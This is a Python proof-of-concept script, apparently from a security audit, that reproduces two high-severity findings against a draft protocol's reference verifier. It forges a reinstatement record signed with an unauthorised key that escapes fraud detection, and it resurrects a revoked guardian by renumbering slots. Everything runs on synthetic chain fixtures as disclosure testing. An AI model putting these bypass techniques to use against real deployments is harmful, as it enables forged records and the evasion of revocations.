#!/usr/bin/env python3
"""
PoC 06 (HIGH H-03 & H-04):
  - H-03: Three `verify_log_fraud` Blind Spots:
      3A: 2-hop dummy checkpoint (`delta >= 2`) gives random-key forged-signature `LogStateRecord`
          100% immunity from BOTH Mode 2 and Mode 3 when omitted from `batch_root` (`9578-9608`).
      3B: Cross-handover Mode 3 (`cp_a.log_id != log_id`) sets `delta_abs = delta_inc = None`,
          disabling `state_seq` over-jump (`absent -> state_seq=999999`) checks (`9829-9843, 9900`).
      3C: Intermediate `{"Link":1,"link":{...}}` (`WIRE_DUPLICATE`) name update poisons Mode 2/3
          signature fraud proofs (`_CONCLUSIVE_FRAUD_SIG_ERRS:9324-9332`, `9565-9576`) while `cp_b` ADMITS!
  - H-04: Revoked Guardian Resurrection via `0x0f` `retain_active` Slot Renumbering (`D19-DEC-4`):
          `guardian_slot` `SEAL_SPENT` closure keyed by mutable `slot` number (`367-368, 7022-7062, 7146-7217`).

Exit 0 iff ALL exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h03_log_fraud_blindspots() -> None:
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    eco = bd11._build_log_ecosystem("h03-fraud", role="notary", with_4_checkpoints=True)
    lid = eco["log_id"]
    iss_pin = eco["iss_role_pin"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    dk = eco["denial_key"]
    # Build clean cp_2 containing rev1 in BOTH batch_root AND denials_root!
    rev1_leaf = sl.log_entry_digest(0x02, eco["rev1_ca"])
    rev1_broot, rev1_pfs = sl.build_merkle_tree([rev1_leaf])
    b2_proof = rev1_pfs[rev1_leaf]
    kv2 = {dk: eco["rev1_ca"]}
    ch_cp2_base = copy.deepcopy(eco["chain_at_cp1"])
    h1_base = ch_cp2_base["txs"][eco["cp1_tx"]]["confirmed_height"]
    cp2_rev_p = {
        "batch_count": 1, "batch_root": rev1_broot,
        "checkpoints_root": sl.ckpt_leaf(1, eco["cp1_sid"]).hex(),
        "cumulative_entries_count": 2, "denials_root": sl.smt_root(kv2),
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1,
        "prev_checkpoint_id": eco["cp1_sid"],
        "prev_log_outpoint": {"txid": eco["cp1_tx"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp2_rev_env = sl.sign_envelope(cp2_rev_p, [iss_sk])
    cp2_rev_sid = sl.checkpoint_state_id(cp2_rev_p)
    cp2_rev_tx = _h32("h03-cp2-rev")
    f2r = sl.encode_opreturn(0x14, sl.content_addr(cp2_rev_env)).hex()
    h2 = h1_base + 2
    ch_cp2_base["txs"][eco["cp1_tx"]]["outputs"]["1"]["spent_by_txid"] = cp2_rev_tx
    ch_cp2_base["txs"][cp2_rev_tx] = {
        "confirmed_height": h2,
        "inputs": [rm.make_policy_input(eco["cp1_tx"], 1, seal_pol)],
        "opreturn_hex": f2r,
        "outputs": {"0": {"script_pubkey_hex": f2r, "value_sat": 0}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }

    # --- 3A: 2-hop dummy checkpoint (delta=2) gives random-key forged reinstatement 100% Mode 2 & Mode 3 immunity! ---
    att_kp = rm._kp("h03-random-stranger-key")
    forged_reinst_p = {
        "denial_key": dk, "genesis": GENESIS_MAIN, "issued_at": 1795219200, "issuer": iss_pin,
        "log_id": lid, "network": "main", "prev_record_id": eco["rev1_ca"],
        "reason_code": "false-positive-cleared", "role": "notary", "state_seq": 2,
        "type": "seallink-log-reinstatement/1",
    }
    forged_reinst = sl.sign_envelope(forged_reinst_p, [att_kp["sk"]])  # RANDOM UNAUTHORIZED KEY!
    forged_reinst_ca = sl.content_addr(forged_reinst)
    kv_forged = {dk: forged_reinst_ca}
    dr_forged = sl.smt_root(kv_forged)

    ch_3a = copy.deepcopy(ch_cp2_base)
    cp3_dummy_tx = _h32("h03-cp3-dummy")
    cp4_tx = _h32("h03-cp4-forged-reinst")
    f3_dummy = sl.encode_opreturn(0x14, _h32("h03-withheld-cp3-preimage")).hex()
    cp4_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,  # forged_reinst OMITTED from batch_root!
        "checkpoints_root": _h32("h03-cp4-croot"),
        "cumulative_entries_count": 2, "denials_root": dr_forged,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": iss_pin, "log_id": lid, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1,
        "prev_checkpoint_id": _h32("h03-withheld-cp3-sid"),
        "prev_log_outpoint": {"txid": cp3_dummy_tx, "vout": 1},
        "role": "notary", "seq": 4, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp4_env = sl.sign_envelope(cp4_p, [iss_sk])
    f4 = sl.encode_opreturn(0x14, sl.content_addr(cp4_env)).hex()

    ch_3a["txs"][cp2_rev_tx]["outputs"]["1"]["spent_by_txid"] = cp3_dummy_tx
    ch_3a["txs"][cp3_dummy_tx] = {
        "confirmed_height": h2 + 2,
        "inputs": [rm.make_policy_input(cp2_rev_tx, 1, seal_pol)],
        "opreturn_hex": f3_dummy,
        "outputs": {"0": {"script_pubkey_hex": f3_dummy, "value_sat": 0}, "1": {"script_pubkey_hex": seal_spk, "spent_by_txid": cp4_tx, "value_sat": 1000}},
    }
    ch_3a["txs"][cp4_tx] = {
        "confirmed_height": h2 + 4,
        "inputs": [rm.make_policy_input(cp3_dummy_tx, 1, seal_pol)],
        "opreturn_hex": f4,
        "outputs": {"0": {"script_pubkey_hex": f4, "value_sat": 0}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_3a, h2 + 20)
    rm.normalize_chain_fixture(ch_3a)
    chv_3a = sv.ChainView(ch_3a)

    # Control: at delta=1 (adjacent cp2 -> cp3), Mode 3 catches the exact same forged_reinst -> ADMIT!
    ch_3a_ctrl = copy.deepcopy(ch_cp2_base)
    cp3_ctrl_p = copy.deepcopy(cp4_p)
    cp3_ctrl_p["seq"] = 3
    cp3_ctrl_p["prev_checkpoint_id"] = cp2_rev_sid
    cp3_ctrl_p["prev_log_outpoint"] = {"txid": cp2_rev_tx, "vout": 1}
    cp3_ctrl_p["checkpoints_root"] = sl.rfc9162_mth([sl.ckpt_leaf(1, eco["cp1_sid"]), sl.ckpt_leaf(2, cp2_rev_sid)]).hex()
    cp3_ctrl_env = sl.sign_envelope(cp3_ctrl_p, [iss_sk])
    cp3_ctrl_tx = _h32("h03-cp3-ctrl")
    f3c = sl.encode_opreturn(0x14, sl.content_addr(cp3_ctrl_env)).hex()
    ch_3a_ctrl["txs"][cp2_rev_tx]["outputs"]["1"]["spent_by_txid"] = cp3_ctrl_tx
    ch_3a_ctrl["txs"][cp3_ctrl_tx] = {
        "confirmed_height": h2 + 2,
        "inputs": [rm.make_policy_input(cp2_rev_tx, 1, seal_pol)],
        "opreturn_hex": f3c,
        "outputs": {"0": {"script_pubkey_hex": f3c, "value_sat": 0}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_3a_ctrl, h2 + 20)
    rm.normalize_chain_fixture(ch_3a_ctrl)
    r_3a_ctrl = v.verify_log_fraud({
        "cp_a": cp2_rev_env, "cp_a_txid": cp2_rev_tx,
        "cp_b": cp3_ctrl_env, "cp_b_txid": cp3_ctrl_tx,
        "fraud_mode": "illegal_reversion", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"], "log_id": lid, "network": "main",
        "rec_a": eco["rev1_env"], "rec_b": forged_reinst, "role": "notary",
        "smt_proof_a": sl.smt_prove(kv2, dk),
        "smt_proof_b": sl.smt_prove(kv_forged, dk),
        "type": "seallink-log-fraud/1",
    }, sv.ChainView(ch_3a_ctrl))

    # EXPLOIT 3A: at delta=2 (cp2 -> cp3_dummy -> cp4), BOTH Mode 2 AND Mode 3 REFUSE!
    r_3a_m2 = v.verify_log_fraud({
        "batch_proof": b2_proof,
        "cp_a": cp2_rev_env, "cp_a_txid": cp2_rev_tx,
        "cp_b": cp4_env, "cp_b_txid": cp4_tx,
        "fraud_mode": "revocation_omission", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"], "log_id": lid, "network": "main",
        "rec_b": forged_reinst, "revocation": eco["rev1_env"], "role": "notary",
        "smt_proof": sl.smt_prove(kv_forged, dk),
        "type": "seallink-log-fraud/1",
    }, chv_3a)
    r_3a_m3 = v.verify_log_fraud({
        "cp_a": cp2_rev_env, "cp_a_txid": cp2_rev_tx,
        "cp_b": cp4_env, "cp_b_txid": cp4_tx,
        "fraud_mode": "illegal_reversion", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"], "log_id": lid, "network": "main",
        "rec_a": eco["rev1_env"], "rec_b": forged_reinst, "role": "notary",
        "smt_proof_a": sl.smt_prove(kv2, dk),
        "smt_proof_b": sl.smt_prove(kv_forged, dk),
        "type": "seallink-log-fraud/1",
    }, chv_3a)

    # --- 3B: Cross-handover Mode 3 disables state_seq over-jump (absent -> state_seq=999999 immune!) ---
    seal1_kp = rm._kp("h03-l1-seal")
    seal1_pol = {"kind": "key", "pk": seal1_kp["comp"]}
    seal1_spk = rm._spk_hex(seal1_pol)
    ch_3b = copy.deepcopy(eco["chain_at_cp1"])
    h1 = ch_3b["txs"][eco["cp1_tx"]]["confirmed_height"]
    cp2_term_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, eco["cp1_sid"]).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "handover_next_policy": seal1_pol, "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": lid, "network": "main",
        "prev_checkpoint_id": eco["cp1_sid"],
        "prev_log_outpoint": {"txid": eco["cp1_tx"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    cp2_term_env = sl.sign_envelope(cp2_term_p, [iss_sk])
    cp2_term_tx = _h32("h03-3b-l0-term")
    l1_gen = {"txid": cp2_term_tx, "vout": 1}
    l1_lid = sl.compute_log_id("main", GENESIS_MAIN, "notary", eco["iss_name"], eco["iss_reg"], l1_gen, predecessor_log_id=lid, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    # Impossible jump: from ABSENT in L0_term -> LogReinstatement(state_seq=999999) in L1_cp2!
    jump_reinst_p = {
        "denial_key": dk, "genesis": GENESIS_MAIN, "issued_at": 1795219200, "issuer": iss_pin,
        "log_id": l1_lid, "network": "main", "prev_record_id": _h32("h03-nonexistent-prev"),
        "reason_code": "false-positive-cleared", "role": "notary", "state_seq": 999999,
        "type": "seallink-log-reinstatement/1",
    }
    jump_reinst = sl.sign_envelope(jump_reinst_p, [iss_sk])
    kv_jump = {dk: sl.content_addr(jump_reinst)}
    l1_cp1_tx = _h32("h03-3b-l1-cp1-withheld")
    l1_cp2_tx = _h32("h03-3b-l1-cp2")
    l1_cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": _h32("h03-3b-l1-croot"),
        "cumulative_entries_count": 0, "denials_root": sl.smt_root(kv_jump),
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": l1_gen,
        "issuer": iss_pin, "log_id": l1_lid, "network": "main",
        "next_log_policy": seal1_pol, "next_log_vout": 1,
        "predecessor_log_id": lid, "prev_checkpoint_id": _h32("h03-3b-l1-cp1-sid"),
        "prev_log_outpoint": {"txid": l1_cp1_tx, "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l1_cp2_env = sl.sign_envelope(l1_cp2_p, [iss_sk])
    f_l0t = sl.encode_opreturn(0x14, sl.content_addr(cp2_term_env)).hex()
    f_l1c1 = sl.encode_opreturn(0x14, _h32("h03-3b-l1-cp1-ca")).hex()
    f_l1c2 = sl.encode_opreturn(0x14, sl.content_addr(l1_cp2_env)).hex()
    ch_3b["txs"][eco["cp1_tx"]]["outputs"]["1"]["spent_by_txid"] = cp2_term_tx
    ch_3b["txs"][cp2_term_tx] = {
        "confirmed_height": h1 + 2, "inputs": [rm.make_policy_input(eco["cp1_tx"], 1, seal_pol)],
        "opreturn_hex": f_l0t, "outputs": {"0": {"script_pubkey_hex": f_l0t, "value_sat": 0}, "1": {"script_pubkey_hex": seal1_spk, "spent_by_txid": l1_cp1_tx, "value_sat": 1000}},
    }
    ch_3b["txs"][l1_cp1_tx] = {
        "confirmed_height": h1 + 4, "inputs": [rm.make_policy_input(cp2_term_tx, 1, seal1_pol)],
        "opreturn_hex": f_l1c1, "outputs": {"0": {"script_pubkey_hex": f_l1c1, "value_sat": 0}, "1": {"script_pubkey_hex": seal1_spk, "spent_by_txid": l1_cp2_tx, "value_sat": 1000}},
    }
    ch_3b["txs"][l1_cp2_tx] = {
        "confirmed_height": h1 + 6, "inputs": [rm.make_policy_input(l1_cp1_tx, 1, seal1_pol)],
        "opreturn_hex": f_l1c2, "outputs": {"0": {"script_pubkey_hex": f_l1c2, "value_sat": 0}, "1": {"script_pubkey_hex": seal1_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_3b, h1 + 20)
    rm.normalize_chain_fixture(ch_3b)
    r_3b_m3 = v.verify_log_fraud({
        "cp_a": cp2_term_env, "cp_a_txid": cp2_term_tx,
        "cp_b": l1_cp2_env, "cp_b_txid": l1_cp2_tx,
        "fraud_mode": "illegal_reversion", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": l1_gen, "log_id": l1_lid, "network": "main",
        "predecessor_chain": [{"checkpoint": cp2_term_env, "checkpoint_txid": cp2_term_tx}],
        "predecessor_log_id": lid, "rec_b": jump_reinst, "role": "notary",
        "smt_proof_a": sl.smt_prove({}, dk),
        "smt_proof_b": sl.smt_prove(kv_jump, dk),
        "type": "seallink-log-fraud/1",
    }, sv.ChainView(ch_3b))

    # --- 3C: Intermediate {"Link":1,"link":{...}} (WIRE_DUPLICATE) update poisons Mode 3 while cp_b ADMITS! ---
    ch_3c = copy.deepcopy(ch_3a_ctrl)
    iss_name = eco["iss_name"]
    iss_pol = eco["iss_pol"]
    iss_spk = bytes.fromhex(rm._spk_hex(iss_pol))
    u_last = ch_3c["names"][iss_name]["updates"][-1]
    u_pois_tx = _h32("h03-3c-poison")
    u_clean_tx = _h32("h03-3c-clean")
    val_pois = sl.jcs_encode({"Link": 1, "link": {"notary": eco["iss_role"]["xonly"]}})
    val_clean = sl.jcs_encode({"link": {"notary": eco["iss_role"]["xonly"]}})
    # Place u_pois at h2 + 1 (INSIDE [h_a=h2, h_b=h2+2]!) and u_clean at h2 + 2 (== h_b)!
    ch_3c["names"][iss_name]["updates"].append({
        "confirmed_height": h2 + 1, "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", iss_spk, name=iss_name.encode(), value=val_pois).hex(),
        "owner_policy": iss_pol, "prev_input": {"sighash_bytes": [1], "txid": u_last["txid"], "vout": 0, "witness_policy": iss_pol},
        "txid": u_pois_tx, "vout": 0,
    })
    ch_3c["names"][iss_name]["updates"].append({
        "confirmed_height": h2 + 2, "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", iss_spk, name=iss_name.encode(), value=val_clean).hex(),
        "owner_policy": iss_pol, "prev_input": {"sighash_bytes": [1], "txid": u_pois_tx, "vout": 0, "witness_policy": iss_pol},
        "txid": u_clean_tx, "vout": 0,
    })
    ch_3c["txs"][u_pois_tx] = {"confirmed_height": h2 + 1, "outputs": {}}
    ch_3c["txs"][u_clean_tx] = {"confirmed_height": h2 + 2, "outputs": {}}
    rm.normalize_chain_fixture(ch_3c)
    chv_3c = sv.ChainView(ch_3c)
    r_3c_cp = v.verify_log_checkpoint(cp3_ctrl_env, cp3_ctrl_tx, chv_3c)
    r_3c_m3 = v.verify_log_fraud({
        "cp_a": cp2_rev_env, "cp_a_txid": cp2_rev_tx,
        "cp_b": cp3_ctrl_env, "cp_b_txid": cp3_ctrl_tx,
        "fraud_mode": "illegal_reversion", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"], "log_id": lid, "network": "main",
        "rec_a": eco["rev1_env"], "rec_b": forged_reinst, "role": "notary",
        "smt_proof_a": sl.smt_prove(kv2, dk),
        "smt_proof_b": sl.smt_prove(kv_forged, dk),
        "type": "seallink-log-fraud/1",
    }, chv_3c)

    print("[H-03 - 0x14 Fraud Blind Spots: 2-Hop Forged-Sig, Cross-Handover Over-Jump, & WIRE_DUPLICATE]")
    print(f"  3A Control (delta=1 forged_reinst Mode 3):          {r_3a_ctrl.verdict}")
    print(f"  3A EXPLOIT (delta=2 dummy hop, forged_reinst):      Mode2={r_3a_m2.refusal_code}, Mode3={r_3a_m3.refusal_code}")
    print(f"  3B EXPLOIT (cross-handover absent->seq=999999):     Mode3={r_3b_m3.verdict}/{r_3b_m3.refusal_code}")
    print(f"  3C EXPLOIT (intermediate WIRE_DUPLICATE in [ha,hb]): cp3={r_3c_cp.verdict}, Mode3={r_3c_m3.verdict}/{r_3c_m3.refusal_code}")

    assert r_3a_ctrl.verdict == "ADMIT"
    assert r_3a_m2.verdict == "REFUSE" and r_3a_m3.verdict == "REFUSE"
    assert r_3b_m3.verdict == "REFUSE" and r_3b_m3.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3c_cp.verdict == "ADMIT" and r_3c_m3.verdict == "REFUSE" and r_3c_m3.refusal_code == "WIRE_DUPLICATE"


def attack_h04_guardian_slot_renumbering_resurrection() -> None:
    """
    D19-DEC-4 keys `guardian_slot` SEAL_SPENT closures by mutable `slot` number
    (`guardian_slot:{oid}:{slot}:{aop}`).
    1. Rev 1 has 2 slots; Slot 2 is active at `aop`.
    2. Mempool halt spends Slot 2 `aop` -> `verify_origin_and_status(..., journal=J)`
       marks Slot 2 `halted` and records closure under `slot=2`.
    3. Mempool halt is evicted (`aop` unspent); confirmed `0x0f` Rev 2 (`revision_size=1`,
       `retain_active(aop)` into **Slot 1**) reaches `roster_eff_h`.
    4. Same verifier + same `journal=J` now looks up `guardian_slot:{oid}:1:{aop}`,
       misses `slot=2`, and RESURRECTS revoked guardian Slot 2 to `slot1=active`!
    """
    fx = rm._build_base_origin_fixture()
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)
    ob = copy.deepcopy(fx["origin_bundle"])
    ch = copy.deepcopy(fx["chain"])
    oid = fx["_origin_id"]
    op = ob["origin"]["payload"]
    gp = op["guardian_policy"]

    # Find Slot 1's active_outpoint (created by Slot 1's 0x12 guardian_record tx)
    gr1 = ob["guardian_records"][0]
    st0, err0 = v.verify_origin_and_status(ob, sv.ChainView(ch))
    assert err0 is None and st0["slots"][1]["state"] == "active"
    aop1 = st0["slots"][1]["active_outpoint"]
    aop1_pol = gr1["payload"]["active_policy"]
    g1_halt_tx = _h32("h04-mempool-halt-slot1")

    # Confirmed 0x0f Rev 2 renumbering Slot 1's active_outpoint into Slot 2 (retain_active) while Slot 1 is new_vacant!
    rost_seal = gp["roster_seal"]
    rost_pol = rost_seal["script_policy"]
    rost_spk = rm._spk_hex(rost_pol)
    h_rost = 749100
    eff_delay = 144  # roster_eff_h = 749244
    rost2_tx = _h32("h04-rost2-tx")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": {"a": gp["disposer_pk"], "b": gp["arbiter_pk"]}}
    vac_spk = rm._spk_hex(vac_pol)
    rost2_p = {
        "arbiter_pk": gp["arbiter_pk"],
        "challenger_pk": gp["challenger_pk"],
        "disposer_pk": gp["disposer_pk"],
        "effective_delay_blocks": eff_delay,
        "genesis": GENESIS_MAIN,
        "issuer": op["issuer"],
        "network": "main",
        "next_roster_policy": rost_pol,
        "next_roster_vout": 1,
        "origin_id": oid,
        "prev_revision": 1,
        "prev_roster_outpoint": {"txid": rost_seal["txid"], "vout": rost_seal["vout"]},
        "quorums": gp["quorums"],
        "revision": 2,
        "revision_size": 2,
        "slots": [
            {"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 2, "slot": 1},
            {"action": "retain_active", "active_outpoint": aop1, "guardian_id": sl.object_id(gr1["payload"]), "slot": 2},
        ],
        "type": "seallink-guardian-roster/1",
    }
    rost2_env = sl.sign_envelope(rost2_p, [fx["_keys"]["reg_cred"]["sk"]])
    f_0f = sl.encode_opreturn(0x0F, sl.content_addr(rost2_env)).hex()
    ob["roster_records"] = [rost2_env]

    ch["txs"][rost_seal["txid"]]["outputs"][str(rost_seal["vout"])]["spent_by_txid"] = rost2_tx
    ch["txs"][rost2_tx] = {
        "confirmed_height": h_rost,
        "inputs": [rm.make_policy_input(rost_seal["txid"], rost_seal["vout"], rost_pol)],
        "opreturn_hex": f_0f,
        "outputs": {
            "0": {"script_pubkey_hex": f_0f, "value_sat": 0},
            "1": {"script_pubkey_hex": rost_spk, "value_sat": 1000},
            "2": {"script_pubkey_hex": vac_spk, "value_sat": 1000},
        },
    }

    # Step 1 (at tip = 749200 < roster_eff_h = 749244): mempool halt spends Slot 1's aop1!
    ch_mp = copy.deepcopy(ch)
    ch_mp["txs"][aop1["txid"]]["outputs"][str(aop1["vout"])]["spent_by_txid"] = g1_halt_tx
    ch_mp["txs"][g1_halt_tx] = {
        "in_mempool": True,
        "inputs": [rm.make_policy_input(aop1["txid"], aop1["vout"], aop1_pol)],
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(aop1_pol), "value_sat": 500}},
    }
    rm.sync_chain_tip(ch_mp, 749200)
    rm.normalize_chain_fixture(ch_mp)

    j = sv.FencedJournal(_h32("h04-journal"), chain_scope=("main", GENESIS_MAIN))
    st_mp, err_mp = v.verify_origin_and_status(ob, sv.ChainView(ch_mp), journal=j)
    assert err_mp is None and st_mp is not None
    slot1_halted = st_mp["slots"][1]["state"]
    closures_step1 = list(j.closures.keys())

    # Control: AFTER mempool eviction at SAME tip 749200 (still Rev 1 Slot 1), Slot 1 STAYS halted!
    ch_evict_r1 = copy.deepcopy(ch)
    rm.sync_chain_tip(ch_evict_r1, 749200)
    rm.normalize_chain_fixture(ch_evict_r1)
    st_r1, err_r1 = v.verify_origin_and_status(ob, sv.ChainView(ch_evict_r1), journal=j)
    assert err_r1 is None and st_r1 is not None
    slot1_ctrl = st_r1["slots"][1]["state"]

    # EXPLOIT: Advance tip to 749300 (>= roster_eff_h=749244): Rev 2 renumbers aop1 into Slot 2 -> RESURRECTED TO active!
    ch_evict_r2 = copy.deepcopy(ch)
    rm.sync_chain_tip(ch_evict_r2, 749300)
    rm.normalize_chain_fixture(ch_evict_r2)
    st_r2, err_r2 = v.verify_origin_and_status(ob, sv.ChainView(ch_evict_r2), journal=j)
    assert err_r2 is None and st_r2 is not None
    slot2_resurrected = st_r2["slots"][2]["state"]

    print("[H-04 - Revoked Guardian Resurrection via 0x0f retain_active Slot Renumbering]")
    print(f"  Step 1 (mempool halt on Rev 1 Slot 1):             slot1={slot1_halted}, closures={closures_step1}")
    print(f"  Control (after eviction, still Rev 1):             slot1={slot1_ctrl} (durable!)")
    print(f"  EXPLOIT (after eviction + Rev 2 1->2 renumber):    rev={st_r2['roster']['revision']}, slot2={slot2_resurrected} (RESURRECTED!)")

    assert slot1_halted in ("halted", "contested_burned") and len(closures_step1) == 1
    assert slot1_ctrl == "halted"
    assert st_r2["roster"]["revision"] == 2 and slot2_resurrected == "active"


if __name__ == "__main__":
    attack_h03_log_fraud_blindspots()
    attack_h04_guardian_slot_renumbering_resurrection()
    print("POC_06_REPRODUCED_OK")
